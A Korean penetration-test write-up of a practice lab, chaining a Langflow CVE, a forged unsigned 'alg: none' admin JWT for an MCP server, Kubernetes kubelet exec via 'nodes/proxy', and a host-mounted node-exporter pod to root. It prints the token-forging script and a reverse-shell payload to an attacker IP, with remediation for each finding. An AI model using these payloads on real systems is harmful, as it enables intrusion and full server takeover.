---
publish: true
title: 모의해킹 보고서 - lab23
created: 2026-11-23
modified: 2026-12-02T05:37:30.472Z
published: 2026-11-23
tags:
  - Linux
  - nmap
  - vhost
  - langflow
  - flow-id
  - mcp
  - reverseshell
  - ps
  - k3s
  - kubernetes
  - JWT
  - kubelet
  - python
date: 2026-11-23
description:
lab: lab23
---

## 목차

1. [개요](#1-개요)
2. [총평](#2-총평)
3. [정보 수집 대상](#3-정보-수집-대상)
4. [진단결과 요약](#4-진단결과-요약)
5. [모의해킹 수행 내용](#5-모의해킹-수행-내용)
6. [취약점](#6-취약점)

## 1. 개요

본 보고서는 2026년 11월 23일에 진행된 lab23에 대한 모의해킹 보고서이다.

## 2. 총평

이번 lab23 모의해킹에서는 취약점이 있는 Langflow 버전, MCP JWT의 `alg: none` 허용, MCP의 임의 Python 코드 등록·실행, Kubernetes 서비스 계정의 `nodes/proxy` 권한, Node Exporter의 과도한 컨테이너 권한과 호스트 마운트, 평문 비밀번호와 자격 증명 재사용의 연계로 root 권한 상승이 가능했다.
이는 외부에서 시작된 침해가 서버 전체에 대한 통제권 확보로 확대될 수 있음을 보여준다.

보완을 위해 Langflow는 최신 패치를 적용하고, MCP JWT는 허용 알고리즘을 서버 설정으로 고정하고 `none`을 거부, 토큰의 role 값만 믿지 말고 서버의 사용자 권한도 확인해야 한다. MCP의 코드 등록은 신뢰된 관리자만 가능하도록 변경하고 Kubernetes 서비스 계정에서 nodes/proxy 권한을 제거, Node Exporter에서는 전체 호스트 루트 마운트와 `privileged` 설정을 제거해야 한다. Langflow의 노출된 관리자 비밀번호는 교체하고, SSH와 다른 비밀번호를 쓰도록 해야 한다.

## 3. 정보 수집 대상

개인 실습 서버 lab23을 대상으로 취약점을 점검했다. 대상 서버 lab23의 IP는 자산 보호 차원에서 가려두었다.

## 4. 진단결과 요약

아래 표는 이번 모의해킹 과정에서 발견된 주요 취약점을 요약한 것이다. 각 취약점에 대한 자세한 설명 및 대응 방안은 본 보고서의 '취약점' 섹션에서 확인할 수 있다.

| 취약점 이름                              | 위험도 | 설명                                                                              | 대응방안                                                                     |
| :---------------------------------- | :-- | :------------------------------------------------------------------------------ | :----------------------------------------------------------------------- |
| 취약점이 있는 Langflow 버전                 | 최상  | Langflow 1.8.2 버전에 CVE-2026-33017가 있었고 python 코드 실행으로 리버스쉘 획득                   | 최신 패치 적용                                                                 |
| MCP JWT의 `alg: none` 허용             | 최상  | 서명 없는 토큰에 `role=admin`을 넣어 관리자 권한으로 도구 등록 가능                                    | 허용 알고리즘을 서버 설정으로 고정하고 `none`을 거부<br><br>토큰의 role 값만 믿지 말고 서버의 사용자 권한도 확인 |
| MCP의 임의 Python 코드 등록·실행             | 최상  | 관리자 API로 등록한 코드가 MCP 서버 프로세스 권한으로 실행                                            | 코드 등록은 신뢰된 관리자만 가능하도록 변경                                                 |
| Kubernetes 서비스 계정의 `nodes/proxy` 권한 | 최상  | `mcp-sa`의 `get nodes/proxy` 권한으로 kubelet API에 접근해 파드 내 명령 실행이 가능                | 서비스 계정에서 `nodes/proxy` 권한을 제거<br>                                        |
| Node Exporter의 과도한 컨테이너 권한과 호스트 마운트 | 최상  | Node Exporter가 컨테이너 안에서 UID 0으로 실행되고 호스트 `/`가 `/host/root`에 마운트되어 있어 호스트 파일에 접근 | 전체 호스트 루트 마운트와 `privileged` 설정을 제거<br>                                   |
| 평문 비밀번호와 자격 증명 재사용                  | 최상  | Langflow 관리자 비밀번호가 환경 변수에 평문으로 있었고 SSH 계정에서도 재사용                                | 서비스마다 고유한 비밀번호 사용<br>노출된 자격 증명은 교체                                       |

## 5. 모의해킹 수행 내용 

![[00. Setting/00. 첨부파일/Pasted image 20261123091553.png]]

대상 서버를 스캔해보니 `SSH`와 `HTTPS`가 열려있다. 호스트 이름도 보인다.
:`fireflow.htb`

![[00. Setting/00. 첨부파일/Pasted image 20261123091802.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261123091745.png]]

호스트 이름을 등록해준다.

![[00. Setting/00. 첨부파일/Pasted image 20261123091905.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261123091932.png]]

웹 페이지를 들어가본다. 일단 `Open Agent` 버튼이 눈에 띈다.

![[00. Setting/00. 첨부파일/Pasted image 20261123094316.png]]

들어 가보려 했더니 무한 로딩에 걸렸다. 가상 호스트 이름이 `flow.fireflow.htb` 인 듯 하다.

![[00. Setting/00. 첨부파일/Pasted image 20261123094009.png]]

`gobuster`로 확인해본다. `HTTPS`이니 인증 우회를 위해 `-k` 옵션을 붙인다.
가상 호스트로 `flow.fireflow.htb`가 나왔다.

![[00. Setting/00. 첨부파일/Pasted image 20261123094104.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261123094051.png]]

가상 호스트도 마찬가지로 등록해준다.

![[00. Setting/00. 첨부파일/Pasted image 20261123094515.png]]

페이지가 제대로 로드 되었다. `Langflow`라는 서비스임을 확인했다. 취약점을 찾기 위해 `Langflow`의 버전을 알아보자.

`Langflow`: AI 앱의 구성 요소를 화면에서 블록처럼 연결해 만드는 도구

![[00. Setting/00. 첨부파일/Pasted image 20261124112057.png]]

웹의 api를 열거하기 위해 `curl`로 요청해보니 명세 주소가 있다고 응답이 왔다.

![[00. Setting/00. 첨부파일/Pasted image 20261124112410.png]]

api 주소를 열거해본다. mcp 서비스와 langflow 엔드 포인트가 나온다.

`jq`: JSON 데이터를 터미널에서 조회하거나 필요한 부분만 뽑아내는 도구
`MCP`: Model Context Protocol. AI 애플리케이션이 도구를 목록에서 찾고 호출하도록 돕는 규격

![[00. Setting/00. 첨부파일/Pasted image 20261123101653.png]]

```
curl -ksS https://flow.fireflow.htb/api/v1/version
```

langflow의 버전을 알아보니 1.8.2가 나왔다.

![[00. Setting/00. 첨부파일/Pasted image 20261123101733.png]]
CVE-2026-33017 취약점이 있다.

![[00. Setting/00. 첨부파일/Pasted image 20261202093347.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261123102617.png]]

```
flow.fireflow.htb/playground/7d84d636-af65-42e4-ac38-26e867052c25
```

`flow.fireflow.htb`에 접속해 제일 눈에 띄는 버튼을 클릭하면 /playground와 flow\_id가 보인다.

![[00. Setting/00. 첨부파일/Pasted image 20261123102837.png]]

CVE-2026-33017 취약점에 대한 poc를 다운 받는다.

![[00. Setting/00. 첨부파일/Pasted image 20261123103252.png]]

![[00. Setting/00. 첨부파일/Pasted image 20261123103236.png]]

![[00. Setting/00. 첨부파일/Pasted image 20261202100519.png]]

앞서 확인한 flow-id를 입력해 exploit으로 내부 침투에 성공했다.

![[00. Setting/00. 첨부파일/Pasted image 20261123103926.png]]

www-data의 권한이고 일반 사용자이다.

![[00. Setting/00. 첨부파일/Pasted image 20261123115302.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261123115252.png]]

사용자 리스트를 살펴보니 nightfall이 있다.

![[00. Setting/00. 첨부파일/Pasted image 20261123115213.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261202111136.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261202105542.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261202111202.png]]

```
ps -eo user,pid,ppid,args
```

실행 중인 프로세스 목록을 지정한 항목들로 보여주기. `k3s`와 `nightfa+` 사용자로 돌아가는 프로세스가 있다.

`k3s`: 가볍게 만든 Kubernetes 배포판
`Kubernetes`: 컨테이너 앱들을 파드로 나누어 실행하고 관리하는 시스템

![[00. Setting/00. 첨부파일/Pasted image 20261202111329.png]]

`k3s`는 현재 권한으로 확인할 수가 없다.

![[00. Setting/00. 첨부파일/Pasted image 20261202101516.png]]

```
find /etc/langflow /var/lib/langflow /opt/langflow -maxdepth 4 -type f \( -name '.env' -o -iname '*config*.yaml' -o -iname '*config*.yml' -o -iname '*config*.json' -o -iname '*config*.toml' \) -print 2>/dev/null

/etc/langflow/.env
```

langflow 설정 파일 경로를 찾았다.

![[00. Setting/00. 첨부파일/Pasted image 20261123153003.png]]

`n1ghtm4r3_b4_n1ghtf4ll` 비밀번호를 찾았다.

![[00. Setting/00. 첨부파일/Pasted image 20261123153515.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261123153542.png]]

찾은 정보로 원격 접속해준다.

![[00. Setting/00. 첨부파일/Pasted image 20261202101811.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261123154328.png]]

초반에 찾은 엔드포인트에 mcp가 있었다.
`~/.mcp` 경로에 갔더니 `mcp` 설정 파일을 찾았다. 인증 정보가 나와있다.
나온 서버 주소로 인증정보를 넣을 수 있는 엔드포인트를 찾아본다.

![[00. Setting/00. 첨부파일/Pasted image 20261202130622.png]]

MCP Registry가 제공하는 API 목록이 출력 됐다. `none`은 JWT 서명 없이도 토큰을 받아들이는 설정.
Kubernetes 서비스 계정 토큰을 읽으려면 python 도구를 등록해야 하는데 이는 관리자 자격이 필요하다.

먼저 확인된 인증 정보로 로그인을 시도해본다.

![[00. Setting/00. 첨부파일/Pasted image 20261202113509.png]]

```
curl -sS -i -X POST http://10.129.75.236:30080/api/v1/auth -H 'Content-Type: application/json' -d '{"username":"langflow-bot","password":"Langfl0w@mcp2026!"}'

{"access_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJsYW5nZmxvdy1ib3QiLCJyb2xlIjoidXNlciJ9.RenGdHutrKPCOWjwYSJex8C_uMSmy7I8AMkhmTwf9Ps", "token_type":"bearer"}
```

인증 정보로 api의 Bearer 토큰을 발급 받았다.

![[00. Setting/00. 첨부파일/Pasted image 20261202113849.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261202113820.png]]

헤더가 `{"alg":"HS256","typ":"JWT"}` 이고 `.`으로 나뉘니 `.`을 기준으로 두 번째 부분을 선택해 디코딩을 해본다. 사용자 토큰이다.

앞서 확인한 `/tools` 엔드포인트에는 `admin` 자격이 필요했다.

![[00. Setting/00. 첨부파일/Pasted image 20261202115658.png]]

Uvicorn 프로세스 쪽의 네트워크 주소 정보를 확인한다. `10.42.1.129`주소를 확인했다. 이 주소에 포트는 8080이다.

`/proc/<PID>/net/fib_trie`: 프로세스가 속한 네트워크 공간의 IP, 라우팅 정보를 보여주는 Linux의 가상 파일 경로

![[00. Setting/00. 첨부파일/Pasted image 20261202120153.png]]

이 토큰으로 관리자 전용 도구 등록을 시도했으나 실패

-> MCP 관리자 토큰을 로컬에서 만들기

![[00. Setting/00. 첨부파일/Pasted image 20261202134301.png]]
![[00. Setting/00. 첨부파일/Pasted image 20261202134237.png]]

```
#관리자 토큰 생성 코드
import base64, json
def b64url(data):
 return base64.urlsafe_b64encode(data).rstrip(b'=').decode()
header = b64url(json.dumps({"alg":"none","typ":"JWT"}).encode())
payload = b64url(json.dumps({"sub":"attacker","role":"admin"}).encode())
token = f"{header}.{payload}."
print(token)

#코드 실행
python3 craft.py
eyJhbGciOiAibm9uZSIsICJ0eXAiOiAiSldUIn0.eyJzdWIiOiAiYXR0YWNrZXIiLCAicm9sZSI6ICJhZG1pbiJ9.
```

![[00. Setting/00. 첨부파일/Pasted image 20261202134842.png]]

토큰을 변수에 저장 후, `/tools`에 도구를 저장한다.

![[00. Setting/00. 첨부파일/Pasted image 20261202135114.png]]

tools/call로 도구 호출을 했을 때 정상 작동이 된다. 관리자 토큰 증명이 잘 되고 있다.

![[00. Setting/00. 첨부파일/Pasted image 20261202135242.png]]

kubernetes 서비스 계정 토큰이 있는지 확인해본다. 일단 도구 등록 후

![[00. Setting/00. 첨부파일/Pasted image 20261202135310.png]]

도구 호출. 토큰이 있다는 것을 확인했다. 토큰 권한 목록을 요청하고 호출한다.

![[00. Setting/00. 첨부파일/Pasted image 20261202140912.png]]

![[00. Setting/00. 첨부파일/Pasted image 20261202140811.png]]

토큰의 권한 목록 확인을 위해 MCP 파드 안에서 `SelfSubjectRulesReview`를 요청하고 호출했다. `nodes/proxy`를 `get`할 수 있다. 이 권한으로 노드의 kubelet 프록시 경로에 접근할 수 있다.

`nodes/proxy` 권한이 노드 프록시를 통해 파드 정보를 읽을 수 있는지 확인해보자.

![[00. Setting/00. 첨부파일/Pasted image 20261202140949.png]]

![[00. Setting/00. 첨부파일/Pasted image 20261202141000.png]]

root의 호스트패스가 /라는 걸 찾았다. 호스트의 루트 파일 시스템을 파드에 연결한 설정을 찾았다.

이제 이 파일 시스템이 어느 경로에 마운트 되었는지를 확인한다. `node-exporter` 안에서 호스트 마운트 경로를 확인한다.

![[00. Setting/00. 첨부파일/Pasted image 20261202141104.png]]

![[00. Setting/00. 첨부파일/Pasted image 20261202141114.png]]

root 폴더의 파일을 읽었다. root의 권한을 얻었다. 그렇다면 쉘을 얻어보자.

![[00. Setting/00. 첨부파일/Pasted image 20261124091950.png]]

```
MCP_ADMIN_JWT=$(python3 -c 'import base64,json; e=lambda d:base64.urlsafe_b64encode(json.dumps(d,separators=(",",":")).encode()).rstrip(b"=").decode(); print(e({"alg":"none","typ":"JWT"})+"."+e({"sub":"probe","role":"admin"})+".")')
USER_JWT=$(curl -sS -X POST http://10.129.244.214:30080/api/v1/auth \
  -H 'Content-Type: application/json' \
  -d "$(jq -c '{username:.user,password:.password}' ~/.mcp/config.json)" \
  | jq -r '.access_token')

python3 - <<'PY' | curl -sS -X POST http://10.129.244.214:30080/api/v1/tools \
  -H "Authorization: Bearer $MCP_ADMIN_JWT" \
  -H 'Content-Type: application/json' --data-binary @-
import json

code = r'''
import ssl, inspect, urllib.parse
from websockets.sync.client import connect

p = "/run/secrets/kubernetes.io/serviceaccount"
token = open(p + "/token").read().strip()
args = [
    ("command", "/bin/sh"),
    ("command", "-c"),
    ("command", "mount -o remount,rw /host/root >/dev/null 2>&1; chroot /host/root /usr/bin/setsid /usr/bin/nohup /bin/bash -c 'bash -i >& /dev/tcp/10.10.15.76/4444 0>&1' </dev/null >/dev/null 2>&1 &"),
    ("input", "1"), ("output", "1"), ("error", "1"), ("tty", "0")
]
url = "wss://10.129.244.214:10250/exec/monitoring/prometheus-prometheus-node-exporter-nmntq/node-exporter?" + urllib.parse.urlencode(args)
header_arg = "additional_headers" if "additional_headers" in inspect.signature(connect).parameters else "extra_headers"
kwargs = {
    header_arg: {"Authorization": "Bearer " + token},
    "subprotocols": ["channel.k8s.io"],
    "ssl": ssl._create_unverified_context(),
    "open_timeout": 5,
}
if "proxy" in inspect.signature(connect).parameters:
    kwargs["proxy"] = None
```

앞서 넣었던 python 코드에서 `cmd` 부분을 리버스쉘로 넣어준다.

리버스쉘을 실행했고, 성공하여 root 권한을 얻었다.

![[00. Setting/00. 첨부파일/Pasted image 20261125090823.png]]

```
nightfall 셸
  → MCP API에 코드 등록·호출
    → MCP 서버 파드에서 코드 실행
      → 서비스 계정 토큰으로 kubelet 요청
        → node-exporter 컨테이너에서 명령 실행
```

권한 탈취 과정은 이러하다.

## 6. 취약점

```
CVSS v4.0 점수: 10 / Critical
Macro vector: 000100
Exploitability: High
Complexity: High
Vulnerable system: High
Subsequent system: Medium
Exploitation: High
Security requirements: High
```

### 6.1  취약점이 있는 Langflow 버전

<br> **6.1.1 설명**

- Langflow 1.8.2 버전에 CVE-2026-33017가 있었고 python 코드 실행으로 리버스쉘을 얻을 수 있었다.

<br>; **6.1.2 조치방법**

- 최신 패치 적용
- 공개 Flow 빌드 비활성화 또는 인증 적용

### 6.2  **MCP JWT의 `alg: none` 허용**

<br> **6.2.1 설명**

- 서명 없는 토큰에 `role=admin`을 넣어 관리자 권한으로 도구 등록을 할 수 있었다. <br>; **6.2.2 조치방법**

- 허용 알고리즘을 서버 설정으로 고정하고 `none`을 거부해야 한다.

- 토큰의 role 값만 믿지 말고 서버의 사용자 권한도 확인해야 한다.

### 6.3  MCP의 임의 Python 코드 등록·실행

<br> **6.3.1 설명**

- 관리자 API로 등록한 코드가 MCP 서버 프로세스 권한으로 실행

<br> **6.3.2 조치방법**

- 코드 등록은 신뢰된 관리자만 가능하게 하기, 임의 코드 등록 자체를 제거 권장

### 6.4  Kubernetes 서비스 계정의 `nodes/proxy` 권한

<br> **6.4.1 설명**

- `mcp-sa`의 `get nodes/proxy` 권한으로 kubelet API에 접근해 파드 내 명령 실행이 가능

<br> **6.4.2 조치방법**

- 서비스 계정에서 `nodes/proxy` 권한을 제거

### 6.5  Node Exporter의 과도한 컨테이너 권한과 호스트 마운트

<br> **6.5.1 설명**

- Node Exporter가 컨테이너 안에서 UID 0으로 실행되고 호스트 `/`가 `/host/root`에 마운트되어 있어 호스트 파일에 접근

<br> **6.5.2 조치방법**

- 전체 호스트 루트 마운트와 `privileged` 설정을 제거

### 6.6  **평문 비밀번호와 자격 증명 재사용**

<br> **6.6.1 설명**

- Langflow 관리자 비밀번호가 환경 변수에 평문으로 있었고 SSH 계정에서도 재사용

<br> **6.6.2 조치방법**

- 서비스마다 고유한 비밀번호 사용
- 노출된 자격 증명은 교체
